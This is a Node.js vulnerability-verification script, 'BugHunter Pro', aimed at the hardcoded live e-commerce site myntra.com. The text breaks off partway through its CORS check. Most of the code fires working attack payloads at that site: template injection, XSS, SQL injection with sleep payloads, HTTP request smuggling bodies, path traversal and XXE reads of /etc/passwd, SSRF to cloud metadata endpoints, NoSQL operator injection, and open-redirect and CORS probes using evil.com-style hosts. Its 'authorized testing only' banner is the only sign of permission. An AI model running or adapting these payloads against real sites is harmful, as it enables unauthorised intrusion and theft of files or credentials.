/**
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  BugHunter Pro v4.0 — FULL FINDING VERIFICATION ENGINE         ║
 * ║  Tests ALL critical/high findings from the Myntra scan          ║
 * ║  AUTHORIZED TESTING ONLY — Unauthorized testing is illegal      ║
 * ╚══════════════════════════════════════════════════════════════════╝
 */

const axios = require('axios');
const { URL } = require('url');

const TARGET = 'https://www.myntra.com/';
const TIMEOUT = 12000;
const RESULTS = [];

const C = {
    r: '\x1b[31m', g: '\x1b[32m', y: '\x1b[33m', c: '\x1b[36m',
    m: '\x1b[35m', b: '\x1b[1m', d: '\x1b[2m', x: '\x1b[0m',
    bg_r: '\x1b[41m', bg_g: '\x1b[42m', bg_y: '\x1b[43m'
};

function log(color, label, msg) { console.log(`  ${C[color]}[${label}]${C.x} ${msg}`); }
function header(title) { console.log(`\n${C.b}${C.c}${'━'.repeat(64)}${C.x}`); console.log(`${C.b}${C.c}  ${title}${C.x}`); console.log(`${C.c}${'━'.repeat(64)}${C.x}`); }
function verdict(id, title, status, reason) {
    const icon = status === 'CONFIRMED' ? `${C.r}${C.b}🔴 CONFIRMED` :
                 status === 'FALSE_POSITIVE' ? `${C.g}✅ FALSE POSITIVE` :
                 status === 'LIKELY_REAL' ? `${C.y}🟡 LIKELY REAL` :
                 `${C.y}⚠️  INCONCLUSIVE`;
    console.log(`\n  ${icon}${C.x} — ${C.b}${title}${C.x}`);
    console.log(`  ${C.d}${reason}${C.x}\n`);
    RESULTS.push({ id, title, status, reason });
}

async function req(url, opts = {}) {
    const start = Date.now();
    try {
        const res = await axios({
            url, timeout: opts.timeout || TIMEOUT, maxRedirects: opts.maxRedirects ?? 5,
            validateStatus: () => true, method: opts.method || 'GET',
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                ...opts.headers
            },
            data: opts.data,
        });
        const elapsed = Date.now() - start;
        const body = typeof res.data === 'string' ? res.data : JSON.stringify(res.data || '');
        return { status: res.status, body, elapsed, headers: res.headers, ok: true };
    } catch (err) {
        return { status: 0, body: '', elapsed: Date.now() - start, headers: {}, ok: false, error: err.message };
    }
}

// ═══════════════════════════════════════════════════════
//  1. SSTI — Template Injection on storeContext / p
// ═══════════════════════════════════════════════════════
async function verifySSTI() {
    header('1. SSTI — Server-Side Template Injection');
    log('c', 'INFO', 'Testing storeContext and p params for template execution...');

    const params = ['storeContext', 'p'];
    const probes = [
        { payload: '{{7*7}}', name: 'Jinja2/Twig', expect: '49' },
        { payload: '{{7*\'7\'}}', name: 'Jinja2 string mul', expect: '7777777' },
        { payload: '${7*7}', name: 'Freemarker/Mako', expect: '49' },
        { payload: '<%= 7*7 %>', name: 'ERB', expect: '49' },
    ];

    // Canary: send random string to check reflection
    const canary = `sstican${Math.random().toString(36).slice(2,8)}`;

    for (const param of params) {
        // Step 1: Canary reflection check
        const canUrl = new URL(TARGET);
        canUrl.searchParams.set(param, canary);
        const canRes = await req(canUrl.toString());
        const reflects = canRes.body.includes(canary);
        log('d', 'CANARY', `${param}="${canary}" → ${reflects ? 'REFLECTED' : 'NOT reflected'} (${canRes.body.length} bytes)`);

        for (const { payload, name, expect } of probes) {
            const testUrl = new URL(TARGET);
            testUrl.searchParams.set(param, payload);
            const res = await req(testUrl.toString());
            const found = res.body.includes(expect);

            if (found && reflects) {
                // Check if the "49" etc. also exists in baseline without any payload
                const baseRes = await req(TARGET);
                const existsInBaseline = baseRes.body.includes(expect);
                if (existsInBaseline) {
                    log('y', 'FP', `"${expect}" exists in baseline response — not from template execution`);
                } else if (expect === '49') {
                    // "49" is a very common number in HTML — check context
                    const idx = res.body.indexOf(expect);
                    const ctx = res.body.substring(Math.max(0, idx - 80), idx + 80);
                    const inPayload = ctx.includes(payload) || ctx.includes(encodeURIComponent(payload));
                    log(inPayload ? 'y' : 'r', inPayload ? 'FP' : 'SUSPICIOUS',
                        `"${expect}" found near: ...${ctx.replace(/\n/g, '\\n').substring(0, 120)}...`);
                }
            } else if (found && !reflects) {
                log('r', 'CRITICAL', `${name}: "${expect}" found but param NOT reflected — REAL SSTI?!`);
            } else {
                log('g', 'CLEAN', `${param} + ${name}: "${expect}" not in response`);
            }
        }

        // Error-based: check for template engine error messages
        const errorPayload = '{{invalid.syntax.$$}}';
        const errUrl = new URL(TARGET);
        errUrl.searchParams.set(param, errorPayload);
        const errRes = await req(errUrl.toString());
        const errorSigs = ['TemplateSyntaxError', 'Jinja2', 'Twig', 'Smarty', 'freemarker',
            'mako', 'Nunjucks', 'Handlebars', 'template error', 'render error'];
        const foundErrors = errorSigs.filter(s => errRes.body.toLowerCase().includes(s.toLowerCase()));
        if (foundErrors.length > 0) {
            log('r', 'ERROR', `Template engine errors found: ${foundErrors.join(', ')}`);
        } else {
            log('g', 'CLEAN', `No template engine errors triggered on ${param}`);
        }
    }

    // Verdict
    const canUrl = new URL(TARGET);
    canUrl.searchParams.set('storeContext', `sstifinal${Date.now()}`);
    const finalRes = await req(canUrl.toString());
    const finalReflects = finalRes.body.includes(`sstifinal`);
    
    if (finalReflects) {
        verdict('ssti', 'SSTI on storeContext', 'FALSE_POSITIVE',
            'Parameter values are reflected in HTML (canonical/meta tags). "49" and template markers appear due to URL reflection, not template execution.');
    } else {
        verdict('ssti', 'SSTI on storeContext', 'INCONCLUSIVE',
            'Could not confirm reflection pattern. Manual testing recommended.');
    }
}

// ═══════════════════════════════════════════════════════
//  2. XSS — Cross-Site Scripting Reflection
// ═══════════════════════════════════════════════════════
async function verifyXSS() {
    header('2. XSS — Cross-Site Scripting');
    log('c', 'INFO', 'Testing if reflected values are HTML-escaped or raw...');

    const param = 'p';
    const probes = [
        { payload: '<script>alert(1)</script>', name: 'Script tag', dangerous: '<script>' },
        { payload: '<img src=x onerror=alert(1)>', name: 'IMG onerror', dangerous: 'onerror=' },
        { payload: '"><svg onload=alert(1)>', name: 'SVG break', dangerous: 'onload=' },
        { payload: `'onmouseover='alert(1)`, name: 'Attr break', dangerous: 'onmouseover' },
        { payload: 'javascript:alert(1)', name: 'JS protocol', dangerous: 'javascript:' },
    ];

    // Check WHERE reflection happens and if HTML encoding is applied
    const testUrl = new URL(TARGET);
    testUrl.searchParams.set(param, '<"test&xss\'>');
    const res = await req(testUrl.toString());

    const rawReflection = res.body.includes('<"test&xss\'>');
    const encodedReflection = res.body.includes('&lt;&quot;test&amp;xss&#39;&gt;') ||
                               res.body.includes('&lt;&quot;test&amp;xss') ||
                               res.body.includes('%3C%22test%26xss');
    const urlEncodedReflection = res.body.includes(encodeURIComponent('<"test&xss\'>'));

    log('d', 'RAW', `Unencoded reflection: ${rawReflection}`);
    log('d', 'ENCODED', `HTML-encoded reflection: ${encodedReflection}`);
    log('d', 'URLENC', `URL-encoded reflection: ${urlEncodedReflection}`);

    if (rawReflection) {
        log('r', 'DANGER', 'Input reflected WITHOUT HTML encoding — XSS likely exploitable!');
    }

    // Find exact reflection context
    const needle = '<"test&xss\'>';
    const idx = res.body.indexOf(needle);
    if (idx >= 0) {
        const context = res.body.substring(Math.max(0, idx - 100), idx + 100);
        log('d', 'CONTEXT', context.replace(/\n/g, '\\n').substring(0, 200));

        // Is it inside an href attribute? (canonical tag)
        if (context.includes('href="') || context.includes('canonical')) {
            log('y', 'NOTE', 'Reflection is inside an href attribute (canonical/link tag)');
            log('y', 'NOTE', 'XSS in href attributes requires breaking out of the attribute context');
        }
    }

    // Test actual payloads
    let xssConfirmed = false;
    for (const { payload, name, dangerous } of probes) {
        const pUrl = new URL(TARGET);
        pUrl.searchParams.set(param, payload);
        const pRes = await req(pUrl.toString());

        // Check if dangerous part survived unencoded
        if (pRes.body.includes(dangerous) && pRes.body.includes(payload)) {
            log('r', 'XSS', `${name}: dangerous markup "${dangerous}" reflected unencoded!`);
            xssConfirmed = true;
        } else if (pRes.body.includes(encodeURIComponent(payload).replace(/%20/g, '+'))) {
            log('g', 'SAFE', `${name}: payload is URL-encoded in reflection`);
        } else {
            log('g', 'SAFE', `${name}: payload filtered or encoded`);
        }
    }

    if (xssConfirmed) {
        verdict('xss', 'Reflected XSS on p parameter', 'LIKELY_REAL',
            'Dangerous HTML markup reflected without encoding. Exploitability depends on reflection context (inside href attribute may limit impact).');
    } else {
        verdict('xss', 'Reflected XSS on p parameter', 'FALSE_POSITIVE',
            'All dangerous payloads are HTML-encoded or URL-encoded in the response. The reflection is safe.');
    }
}

// ═══════════════════════════════════════════════════════
//  3. SQL Injection
// ═══════════════════════════════════════════════════════
async function verifySQLi() {
    header('3. SQL Injection');
    log('c', 'INFO', 'Testing for SQL errors and boolean/time-based blind SQLi...');

    const param = 'p';
    const baseUrl = new URL(TARGET);
    baseUrl.searchParams.set(param, 'normaltest');
    const baseRes = await req(baseUrl.toString());
    const baseLen = baseRes.body.length;
    const baseTime = baseRes.elapsed;

    const sqlErrors = [
        /SQL syntax/i, /mysql_fetch/i, /ORA-\d{5}/i, /PostgreSQL.*ERROR/i,
        /Microsoft OLE DB/i, /ODBC SQL/i, /sqlite/i, /SQLSTATE/i,
        /You have an error in your SQL/i, /unclosed quotation/i,
        /PDOException/i, /java\.sql\.SQLException/i, /near ".*": syntax error/i
    ];

    // Error-based
    const errorPayloads = ["'", "''", "\"", "' OR '1'='1", "1' AND 1=CONVERT(int,@@version)--"];
    let sqlErrorFound = false;

    for (const payload of errorPayloads) {
        const tUrl = new URL(TARGET);
        tUrl.searchParams.set(param, payload);
        const res = await req(tUrl.toString());
        const matched = sqlErrors.filter(e => e.test(res.body));
        if (matched.length > 0) {
            log('r', 'SQLERR', `Payload "${payload}" triggered: ${matched.map(m => m.source).join(', ')}`);
            sqlErrorFound = true;
        } else {
            log('g', 'CLEAN', `"${payload}" → no SQL errors (status ${res.status})`);
        }
    }

    // Boolean-based: compare AND 1=1 vs AND 1=2
    const trueUrl = new URL(TARGET); trueUrl.searchParams.set(param, "' AND '1'='1");
    const falseUrl = new URL(TARGET); falseUrl.searchParams.set(param, "' AND '1'='2");
    const trueRes = await req(trueUrl.toString());
    const falseRes = await req(falseUrl.toString());
    const lenDiff = Math.abs(trueRes.body.length - falseRes.body.length);
    log('d', 'BOOLEAN', `AND-true: ${trueRes.body.length} bytes | AND-false: ${falseRes.body.length} bytes | diff: ${lenDiff}`);
    
    const boolSuspicious = lenDiff > 500 && Math.abs(trueRes.body.length - baseLen) < 200;
    if (boolSuspicious) {
        log('y', 'MAYBE', 'Significant response difference between true/false conditions');
    } else {
        log('g', 'CLEAN', 'No significant boolean-based difference');
    }

    // Time-based
    log('d', 'INFO', `Baseline response time: ${baseTime}ms`);
    const timePayloads = [
        { p: "' AND SLEEP(5)--", name: 'MySQL SLEEP' },
        { p: "'; WAITFOR DELAY '0:0:5'--", name: 'MSSQL WAITFOR' },
        { p: "'; SELECT pg_sleep(5)--", name: 'PostgreSQL pg_sleep' },
    ];

    let timeSuspicious = false;
    for (const { p, name } of timePayloads) {
        const tUrl = new URL(TARGET);
        tUrl.searchParams.set(param, p);
        const res = await req(tUrl.toString(), { timeout: 15000 });
        const delta = res.elapsed - baseTime;
        if (delta > 4000) {
            log('r', 'DELAY', `${name}: ${res.elapsed}ms (+${delta}ms) — SUSPICIOUS!`);
            timeSuspicious = true;
        } else {
            log('g', 'NORMAL', `${name}: ${res.elapsed}ms (+${delta}ms)`);
        }
    }

    if (sqlErrorFound) {
        verdict('sqli', 'SQL Injection', 'LIKELY_REAL', 'SQL database error messages triggered. Needs manual sqlmap verification.');
    } else if (timeSuspicious) {
        verdict('sqli', 'Time-based Blind SQLi', 'LIKELY_REAL', 'Significant time delays with sleep payloads. Needs confirmation with varied sleep times.');
    } else {
        verdict('sqli', 'SQL Injection', 'FALSE_POSITIVE', 'No SQL errors, no boolean differences, no timing anomalies. Likely reflection-based FP.');
    }
}

// ═══════════════════════════════════════════════════════
//  4. HTTP Request Smuggling
// ═══════════════════════════════════════════════════════
async function verifySmuggling() {
    header('4. HTTP Request Smuggling');
    log('c', 'INFO', 'Testing CL.TE, TE.CL, and TE.TE confusion...');

    // Baseline timing
    const baseRes = await req(TARGET, { method: 'POST', data: 'x=1', headers: { 'Content-Type': 'application/x-www-form-urlencoded' } });
    log('d', 'BASELINE', `POST baseline: ${baseRes.elapsed}ms, status ${baseRes.status}`);

    const tests = [
        {
            name: 'CL.TE Basic',
            headers: { 'Content-Length': '4', 'Transfer-Encoding': 'chunked', 'Content-Type': 'application/x-www-form-urlencoded' },
            body: '0\r\n\r\nX'
        },
        {
            name: 'TE.CL Basic',
            headers: { 'Transfer-Encoding': 'chunked', 'Content-Length': '3', 'Content-Type': 'application/x-www-form-urlencoded' },
            body: '1\r\nX\r\n0\r\n\r\n'
        },
        {
            name: 'TE.TE Double Value',
            headers: { 'Transfer-Encoding': 'chunked, identity', 'Content-Type': 'application/x-www-form-urlencoded' },
            body: '0\r\n\r\n'
        },
        {
            name: 'TE.TE Tab Obfuscation',
            headers: { 'Transfer-Encoding': '\tchunked', 'Content-Type': 'application/x-www-form-urlencoded' },
            body: '0\r\n\r\n'
        },
    ];

    let smugglingSuspicious = false;
    for (const test of tests) {
        const res = await req(TARGET, { method: 'POST', headers: test.headers, data: test.body, timeout: 15000 });
        const delta = res.elapsed - baseRes.elapsed;

        const statusAbnormal = res.status === 400 || res.status === 501;
        const timingAbnormal = delta > 4000;
        const connReset = res.error && (res.error.includes('ECONNRESET') || res.error.includes('ECONNABORTED'));

        if (timingAbnormal) {
            log('y', 'DELAY', `${test.name}: ${res.elapsed}ms (+${delta}ms) — potential smuggling`);
            smugglingSuspicious = true;
        } else if (statusAbnormal) {
            log('y', 'STATUS', `${test.name}: status ${res.status} — server may process CL/TE differently`);
        } else if (connReset) {
            log('y', 'CONNRST', `${test.name}: connection ${res.error} — backend confusion possible`);
            smugglingSuspicious = true;
        } else {
            log('g', 'NORMAL', `${test.name}: ${res.elapsed}ms, status ${res.status}`);
        }
    }

    if (smugglingSuspicious) {
        verdict('smuggling', 'HTTP Request Smuggling', 'INCONCLUSIVE',
            'Timing anomalies or connection resets detected. Akamai CDN may be normalizing headers. Needs Burp Suite Turbo Intruder for definitive confirmation.');
    } else {
        verdict('smuggling', 'HTTP Request Smuggling', 'FALSE_POSITIVE',
            'No timing delays, no connection resets, no status anomalies. CDN/WAF normalizes conflicting headers.');
    }
}

// ═══════════════════════════════════════════════════════
//  5. Path Traversal / LFI
// ═══════════════════════════════════════════════════════
async function verifyPathTraversal() {
    header('5. Path Traversal / Local File Inclusion');
    log('c', 'INFO', 'Testing p parameter for file read capabilities...');

    const param = 'p';
    const probes = [
        { payload: '../../../../etc/passwd', sigs: ['root:', 'bin:', 'nobody:'], name: '/etc/passwd' },
        { payload: '..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts', sigs: ['localhost'], name: 'win hosts' },
        { payload: '....//....//....//etc/passwd', sigs: ['root:'], name: 'double-dot bypass' },
        { payload: '/proc/self/environ', sigs: ['PATH=', 'HOME='], name: '/proc/self/environ' },
        { payload: 'file:///etc/passwd', sigs: ['root:'], name: 'file:// protocol' },
        { payload: 'php://filter/read=convert.base64-encode/resource=index', sigs: ['PD', 'PCFET'], name: 'PHP filter' },
    ];

    // Baseline body to compare
    const baseRes = await req(TARGET);
    let pathConfirmed = false;

    for (const { payload, sigs, name } of probes) {
        const tUrl = new URL(TARGET);
        tUrl.searchParams.set(param, payload);
        const res = await req(tUrl.toString());

        const foundSigs = sigs.filter(s => res.body.includes(s) && !baseRes.body.includes(s));
        if (foundSigs.length > 0) {
            log('r', 'CRITICAL', `${name}: Found file signatures "${foundSigs.join(', ')}" NOT in baseline!`);
            pathConfirmed = true;
        } else {
            log('g', 'CLEAN', `${name}: no file content detected`);
        }
    }

    if (pathConfirmed) {
        verdict('lfi', 'Path Traversal / LFI', 'CONFIRMED', 'File signatures found that do not exist in normal response. Server-side file read confirmed.');
    } else {
        verdict('lfi', 'Path Traversal / LFI', 'FALSE_POSITIVE', 'No file content signatures found. Payloads are reflected but not executed.');
    }
}

// ═══════════════════════════════════════════════════════
//  6. SSRF — Server-Side Request Forgery
// ═══════════════════════════════════════════════════════
async function verifySSRF() {
    header('6. SSRF — Server-Side Request Forgery');
    log('c', 'INFO', 'Testing p parameter for internal resource access...');

    const param = 'p';
    const baseRes = await req(TARGET);
    const baseLen = baseRes.body.length;

    const probes = [
        { url: 'http://127.0.0.1', sigs: [], name: 'Localhost' },
        { url: 'http://169.254.169.254/latest/meta-data/', sigs: ['ami-', 'instance-id', 'iam'], name: 'AWS IMDS' },
        { url: 'http://metadata.google.internal/computeMetadata/v1/', sigs: ['project'], name: 'GCP Metadata' },
        { url: 'file:///etc/passwd', sigs: ['root:'], name: 'File protocol' },
    ];

    let ssrfSuspicious = false;
    for (const { url, sigs, name } of probes) {
        const tUrl = new URL(TARGET);
        tUrl.searchParams.set(param, url);
        const res = await req(tUrl.toString());

        const foundSigs = sigs.filter(s => res.body.toLowerCase().includes(s.toLowerCase()) && !baseRes.body.toLowerCase().includes(s.toLowerCase()));
        const sizeDiff = Math.abs(res.body.length - baseLen);

        if (foundSigs.length > 0) {
            log('r', 'SSRF', `${name}: internal signatures found: ${foundSigs.join(', ')}`);
            ssrfSuspicious = true;
        } else if (sizeDiff > 5000) {
            log('y', 'SIZEDIFF', `${name}: response size differs by ${sizeDiff} bytes`);
        } else {
            log('g', 'CLEAN', `${name}: no internal access indicators`);
        }
    }

    if (ssrfSuspicious) {
        verdict('ssrf', 'SSRF', 'LIKELY_REAL', 'Internal resource signatures detected. Verify with out-of-band (Burp Collaborator/webhook.site).');
    } else {
        verdict('ssrf', 'SSRF', 'FALSE_POSITIVE', 'No internal resource access detected. URL values reflected but not fetched server-side.');
    }
}

// ═══════════════════════════════════════════════════════
//  7. NoSQL Injection
// ═══════════════════════════════════════════════════════
async function verifyNoSQLi() {
    header('7. NoSQL Injection');
    log('c', 'INFO', 'Testing MongoDB operator injection on parameters...');

    const baseRes = await req(TARGET);
    const baseLen = baseRes.body.length;

    const mongoErrors = [/MongoError/i, /CastError/i, /BSON/i, /ObjectId/i, /E11000/i, /unknown operator/i, /failed to parse/i];

    const probes = [
        { url: `${TARGET}?p[$ne]=test`, name: '$ne operator' },
        { url: `${TARGET}?p[$gt]=`, name: '$gt operator' },
        { url: `${TARGET}?p[$regex]=.*`, name: '$regex operator' },
        { url: `${TARGET}?p[$exists]=true`, name: '$exists operator' },
    ];

    let nosqlSuspicious = false;
    for (const { url, name } of probes) {
        const res = await req(url);
        const errors = mongoErrors.filter(e => e.test(res.body));
        const sizeDiff = Math.abs(res.body.length - baseLen);

        if (errors.length > 0) {
            log('r', 'NOSQL', `${name}: MongoDB errors: ${errors.map(e => e.source).join(', ')}`);
            nosqlSuspicious = true;
        } else if (sizeDiff > 1000) {
            log('y', 'SIZEDIFF', `${name}: response size change of ${sizeDiff} bytes`);
        } else {
            log('g', 'CLEAN', `${name}: no errors, normal response`);
        }
    }

    // Test JSON body too
    try {
        const jsonRes = await req(TARGET, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            data: JSON.stringify({ p: { '$ne': '' } })
        });
        const jsonErrors = mongoErrors.filter(e => e.test(jsonRes.body));
        if (jsonErrors.length > 0) {
            log('r', 'NOSQL', `JSON $ne: errors found: ${jsonErrors.map(e => e.source).join(', ')}`);
            nosqlSuspicious = true;
        }
    } catch { }

    verdict('nosqli', 'NoSQL Injection', nosqlSuspicious ? 'LIKELY_REAL' : 'FALSE_POSITIVE',
        nosqlSuspicious ? 'MongoDB error signatures detected.' : 'No NoSQL errors or response anomalies. Operators treated as regular strings.');
}

// ═══════════════════════════════════════════════════════
//  8. XXE — XML External Entity
// ═══════════════════════════════════════════════════════
async function verifyXXE() {
    header('8. XXE — XML External Entity Injection');
    log('c', 'INFO', 'Sending XML payloads with DTD entity declarations...');

    const payloads = [
        {
            name: 'Basic XXE /etc/passwd',
            body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`,
            sigs: ['root:', 'bin:'],
            ct: 'application/xml'
        },
        {
            name: 'XXE /etc/hostname',
            body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>`,
            sigs: [],
            ct: 'application/xml'
        },
        {
            name: 'SVG XXE',
            body: `<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`,
            sigs: ['root:'],
            ct: 'image/svg+xml'
        },
        {
            name: 'SOAP XXE',
            body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><test>&xxe;</test></soap:Body></soap:Envelope>`,
            sigs: ['root:'],
            ct: 'text/xml'
        },
    ];

    const xmlErrors = [/XML.*pars/i, /SAXParse/i, /XMLSyntax/i, /DOMDocument/i, /ENTITY.*not.*allowed/i, /DOCTYPE.*not.*allowed/i, /external.*entity/i];

    let xxeSuspicious = false;
    for (const { name, body, sigs, ct } of payloads) {
        const res = await req(TARGET, { method: 'POST', data: body, headers: { 'Content-Type': ct } });

        const foundSigs = sigs.filter(s => res.body.includes(s));
        const foundErrors = xmlErrors.filter(e => e.test(res.body));

        if (foundSigs.length > 0) {
            log('r', 'XXE', `${name}: file content signatures found: ${foundSigs.join(', ')}`);
            xxeSuspicious = true;
        } else if (foundErrors.length > 0) {
            log('y', 'XMLERR', `${name}: XML parser errors: ${foundErrors.map(e => e.source).join(', ')}`);
        } else {
            log('g', 'CLEAN', `${name}: status ${res.status}, no file content or errors`);
        }
    }

    verdict('xxe', 'XXE Injection', xxeSuspicious ? 'CONFIRMED' : 'FALSE_POSITIVE',
        xxeSuspicious ? 'File content retrieved via XML entity expansion!' : 'Server does not process XML bodies. Returns standard HTML regardless.');
}

// ═══════════════════════════════════════════════════════
//  9. Open Redirect
// ═══════════════════════════════════════════════════════
async function verifyRedirect() {
    header('9. Open Redirect');
    log('c', 'INFO', 'Testing common redirect parameter names...');

    const redirectParams = ['redirect', 'redirect_uri', 'next', 'returnTo', 'goto', 'url', 'continue', 'return', 'target'];
    const evil = 'https://evil-attacker.com';

    let redirectFound = false;
    for (const param of redirectParams) {
        const tUrl = `${TARGET}?${param}=${encodeURIComponent(evil)}`;
        const res = await req(tUrl, { maxRedirects: 0 });
        const location = res.headers['location'] || '';

        if (location.includes('evil') || location.includes('attacker')) {
            log('r', 'REDIRECT', `?${param}= → Location: ${location}`);
            redirectFound = true;
        } else if (res.status >= 300 && res.status < 400) {
            log('y', 'REDIR', `?${param}= → ${res.status} Location: ${location}`);
        } else {
            log('g', 'CLEAN', `?${param}= → status ${res.status}, no redirect`);
        }
    }

    // Also test p parameter
    const pUrl = new URL(TARGET);
    pUrl.searchParams.set('p', evil);
    const pRes = await req(pUrl.toString(), { maxRedirects: 0 });
    if ((pRes.headers['location'] || '').includes('evil')) {
        log('r', 'REDIRECT', `?p= → redirects to evil URL`);
        redirectFound = true;
    }

    verdict('redirect', 'Open Redirect', redirectFound ? 'CONFIRMED' : 'FALSE_POSITIVE',
        redirectFound ? 'Server redirects to attacker-controlled URLs!' : 'No open redirect. Server returns 200 for all tested params.');
}

// ═══════════════════════════════════════════════════════
//  10. Cookie Security
// ═══════════════════════════════════════════════════════
async function verifyCookies() {
    header('10. Cookie Security Analysis');
    log('c', 'INFO', 'Analyzing Set-Cookie headers...');

    const res = await req(TARGET);
    const setCookies = res.headers['set-cookie'];
    const cookies = Array.isArray(setCookies) ? setCookies : (setCookies ? [setCookies] : []);

    if (cookies.length === 0) {
        log('y', 'NOTE', 'No Set-Cookie headers on homepage. Cookies may be set after login.');
        verdict('cookies', 'Cookie Security', 'INCONCLUSIVE', 'No cookies set on unauthenticated request. Login-flow testing needed.');
        return;
    }

    log('d', 'INFO', `Found ${cookies.length} cookie(s)`);

    let issues = [];
    for (const c of cookies) {
        const name = c.split('=')[0].trim();
        const value = (c.split('=')[1] || '').split(';')[0];
        const httpOnly = /httponly/i.test(c);
        const secure = /;\s*secure/i.test(c);
        const sameSite = (c.match(/samesite\s*=\s*(strict|lax|none)/i) || [])[1] || 'MISSING';
        const isSession = /session|sess|sid|token|auth|jwt|login/i.test(name);

        console.log(`\n  ${C.b}Cookie: ${name}${C.x}`);
        console.log(`  ${C.d}Value length: ${value.length} chars${C.x}`);
        console.log(`  ${C.d}Full: ${c.substring(0, 150)}...${C.x}`);

        // Flags
        log(httpOnly ? 'g' : 'y', httpOnly ? 'OK' : 'MISSING', `HttpOnly: ${httpOnly}`);
        log(secure ? 'g' : 'y', secure ? 'OK' : 'MISSING', `Secure: ${secure}`);
        log(sameSite !== 'MISSING' && sameSite.toLowerCase() !== 'none' ? 'g' : 'y',
            sameSite !== 'MISSING' ? 'SET' : 'MISSING', `SameSite: ${sameSite}`);

        if (!httpOnly) issues.push(`${name}: missing HttpOnly`);
        if (!secure) issues.push(`${name}: missing Secure`);
        if (sameSite === 'MISSING' || sameSite.toLowerCase() === 'none') issues.push(`${name}: SameSite=${sameSite}`);

        if (isSession && value.length < 16) {
            log('r', 'ENTROPY', `Session cookie "${name}" has only ${value.length} char(s) — GUESSABLE!`);
            issues.push(`${name}: low entropy (${value.length} chars)`);
        }
    }

    // Session fixation check
    log('d', 'INFO', 'Checking session fixation...');
    const res2 = await req(TARGET);
    const cookies2 = Array.isArray(res2.headers['set-cookie']) ? res2.headers['set-cookie'] : (res2.headers['set-cookie'] ? [res2.headers['set-cookie']] : []);
    for (const c1 of cookies) {
        const name1 = c1.split('=')[0].trim();
        const val1 = (c1.split('=')[1] || '').split(';')[0];
        const match = cookies2.find(c => c.split('=')[0].trim() === name1);
        if (match) {
            const val2 = (match.split('=')[1] || '').split(';')[0];
            if (val1 === val2 && val1.length > 0) {
                log('y', 'FIXATION', `"${name1}" same value across requests — potential session fixation`);
                issues.push(`${name1}: possible session fixation`);
            } else {
                log('g', 'OK', `"${name1}" changes between requests — good`);
            }
        }
    }

    if (issues.length > 0) {
        verdict('cookies', 'Cookie Security Issues', 'LIKELY_REAL',
            `Found ${issues.length} issue(s): ${issues.join('; ')}`);
    } else {
        verdict('cookies', 'Cookie Security', 'FALSE_POSITIVE', 'All cookies properly configured with security flags.');
    }
}

// ═══════════════════════════════════════════════════════
//  11. Security Headers
// ═══════════════════════════════════════════════════════
async function verifyHeaders() {
    header('11. Security Headers');
    log('c', 'INFO', 'Checking security header presence and configuration...');

    const res = await req(TARGET);
    const h = res.headers;

    const checks = [
        { name: 'content-security-policy', label: 'CSP', critical: true },
        { name: 'strict-transport-security', label: 'HSTS', critical: true },
        { name: 'x-frame-options', label: 'X-Frame-Options', critical: false },
        { name: 'x-content-type-options', label: 'X-Content-Type-Options', critical: false },
        { name: 'referrer-policy', label: 'Referrer-Policy', critical: false },
        { name: 'permissions-policy', label: 'Permissions-Policy', critical: false },
        { name: 'cross-origin-opener-policy', label: 'COOP', critical: false },
    ];

    let issues = [];
    for (const { name, label, critical } of checks) {
        const val = h[name];
        if (!val) {
            log(critical ? 'r' : 'y', 'MISSING', `${label} header not present`);
            issues.push(`Missing ${label}`);
        } else {
            let weak = false;
            if (name === 'content-security-policy' && (val.includes('unsafe-inline') || val.includes('unsafe-eval'))) {
                log('y', 'WEAK', `CSP has unsafe directives: ${val.substring(0, 100)}...`);
                issues.push('CSP with unsafe-inline/eval');
                weak = true;
            }
            if (name === 'strict-transport-security') {
                const maxAge = parseInt((val.match(/max-age=(\d+)/) || [])[1] || '0');
                if (maxAge < 31536000) {
                    log('y', 'WEAK', `HSTS max-age=${maxAge} (should be ≥31536000)`);
                    issues.push(`Weak HSTS max-age (${maxAge})`);
                    weak = true;
                }
            }
            if (!weak) log('g', 'PRESENT', `${label}: ${val.substring(0, 80)}`);
        }
    }

    // Info leak headers
    const leaky = ['server', 'x-powered-by', 'x-aspnet-version', 'x-aspnetmvc-version'];
    for (const lh of leaky) {
        if (h[lh]) {
            log('y', 'LEAKED', `${lh}: ${h[lh]}`);
            issues.push(`Info leak: ${lh}=${h[lh]}`);
        }
    }

    verdict('headers', 'Security Headers', issues.length > 0 ? 'LIKELY_REAL' : 'FALSE_POSITIVE',
        issues.length > 0 ? `${issues.length} issue(s): ${issues.join('; ')}` : 'All security headers properly configured.');
}

// ═══════════════════════════════════════════════════════
//  12. CORS Misconfiguration
// ═══════════════════════════════════════════════════════
async function verifyCORS() {
    header('12. CORS Misconfiguration');
    log('c', 'INFO', 'Testing with various malicious Origin headers...');

    const origins = [
        'https://evil.com',
        'null',
        `https://sub.${new URL(TARGET).hostname}`,
        `https://${new URL(TARGET).hostname}.evil.com`,
    ];

    let corsIssue = false;
    for (const origin of origins) {
        const res = await req(TARGET, { headers: { 'Origin': origin } });
        const acao = res.headers['access-control-allow-origin'] || '';
        const acac = res.headers['access-control-allow-credentials'] || '';

        if (acao === '*') {
            log('y', 'WILDCARD', `ACAO: * (Origin: ${origin})`);
            corsIssue = true;
        } else if (acao === origin) {
            log('r', 'REFLECTED', `ACAO reflects "${origin}"${acac === 'true' ? ' WITH credentials — CRITICAL!' : ''}`);
            corsIssue = true;
        } else if (acao) {
            log('g', 'OK', `Origin: ${origin} → ACAO: ${acao}`);
        } else {
            log('g', 'OK', `Origin: ${origin} → no ACAO header (good)`);
        }
    }

